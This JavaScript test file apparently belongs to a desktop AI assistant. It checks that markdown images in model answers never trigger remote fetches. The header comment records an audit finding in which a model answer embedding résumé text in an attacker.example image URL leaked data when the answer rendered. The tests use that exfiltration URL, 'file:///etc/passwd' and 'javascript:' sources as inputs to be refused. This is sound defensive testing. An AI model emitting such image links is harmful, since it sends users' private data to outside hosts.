// Remote images in AI answers are never fetched (audit 2026-12-02).
//
// ![x](https://attacker.example/p?d=<résumé text>) in a model answer became a
// real <img>, and the renderer CSP (img-src https:) let Chromium fetch it the
// moment the answer rendered. Every ReactMarkdown in the renderer now renders
// images through MarkdownImage, which only draws data:image (not SVG) and blob:
// sources and shows anything else as its alt text.
//
// Pure renderer logic; no platform branch.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync, readdirSync, statSync } from 'node:fs';
import { dirname, join, relative } from 'node:path';
import { fileURLToPath } from 'node:url';
import { isInlineMarkdownImageSrc, refusedMarkdownImageText } from '../markdownImagePolicy.mjs';
import { renderStreamingMarkdown } from '../../streamingMarkdown.ts';

const HERE = dirname(fileURLToPath(import.meta.url));
const SRC = join(HERE, '../../..');

test('remote and local-file images are refused', () => {
    for (const src of ['https://attacker.example/p?d=secret', 'http://x.test/a.png', '//x.test/a.png',
        'file:///etc/passwd', 'javascript:alert(1)', '/assets/x.png', 'x.png', '', undefined, null, 42]) {
        assert.equal(isInlineMarkdownImageSrc(src), false, String(src));
    }
});

test('SVG data URLs are refused (they can carry their own fetches)', () => {
    assert.equal(isInlineMarkdownImageSrc('data:image/svg+xml;base64,PHN2Zz4='), false);
    assert.equal(isInlineMarkdownImageSrc(' DATA:IMAGE/SVG+XML,<svg/>'), false);
});

test('images already in the page are drawn', () => {
    assert.equal(isInlineMarkdownImageSrc('data:image/png;base64,iVBORw0KGgo='), true);
    assert.equal(isInlineMarkdownImageSrc('data:image/jpeg;base64,/9j/'), true);
    assert.equal(isInlineMarkdownImageSrc('blob:file:///3f0c-…'), true);
});

test('a refused image leaves only its alt text', () => {
    assert.equal(refusedMarkdownImageText('  chart of results '), 'chart of results');
    assert.equal(refusedMarkdownImageText(undefined), '');
});

test('the overlay\'s streaming renderer (marked → DOMPurify → innerHTML) draws no remote image either', () => {
    const html = renderStreamingMarkdown('See ![chart of results](https://attacker.example/p?d=secret) now');
    assert.ok(!/<img/i.test(html), html);
    assert.ok(!html.includes('attacker.example'), html);
    assert.match(html, /<em>chart of results<\/em>/);
    assert.ok(!/<img/i.test(renderStreamingMarkdown('![](http://x.test/a.png)')));
    assert.ok(!/<img/i.test(renderStreamingMarkdown('![x](data:image/svg+xml;base64,PHN2Zz4=)')));
    const inline = renderStreamingMarkdown('![dot](data:image/png;base64,iVBORw0KGgo=)');
    assert.match(inline, /<img src="data:image\/png;base64,iVBORw0KGgo=" alt="dot">/);
    assert.match(renderStreamingMarkdown('![a "q" <b>](https://x.test/a.png)'), /<em>a &quot;q&quot; &lt;b&gt;<\/em>/);
});

function walk(dir, out = []) {
    for (const name of readdirSync(dir)) {
        if (name === '__tests__' || name === 'node_modules') continue;
        const p = join(dir, name);
        if (statSync(p).isDirectory()) walk(p, out);
        else if (p.endsWith('.tsx')) out.push(p);
    }
    return out;
}

test('every <ReactMarkdown> in the renderer passes components that override img', () => {
    const files = walk(SRC).filter((f) => /<ReactMarkdown\b/.test(readFileSync(f, 'utf8')));
    assert.ok(files.length >= 4, 'expected the overlay, chats, meeting page and notepad');
    for (const f of files) {
        const src = readFileSync(f, 'utf8');
        const rel = relative(SRC, f);
        assert.match(src, /import \{ MarkdownImage \} from '[./]+(components\/)?MarkdownImage';/, `${rel} must import MarkdownImage`);
        const uses = [...src.matchAll(/<ReactMarkdown\b[\s\S]*?>/g)].map((m) => m[0]);
        for (const use of uses) {
            assert.match(use, /components=\{/, `${rel}: a <ReactMarkdown> without components draws remote images: ${use.slice(0, 120)}`);
        }
    }
    const overlay = readFileSync(join(SRC, 'components/NativelyInterface.tsx'), 'utf8');
    for (const k of ['standard', 'codeText', 'whatToAnswerText', 'recapText', 'followUpQuestionsText', 'shortenText']) {
        assert.match(overlay, new RegExp(`      ${k}: \\{\\n        img: MarkdownImage,`), `overlay map ${k} must override img`);
    }
    const meeting = readFileSync(join(SRC, 'components/MeetingDetails.tsx'), 'utf8');
    assert.equal((meeting.match(/img: MarkdownImage/g) || []).length, 4, 'MeetingDetails: answers, thesis, summary, notes');
});
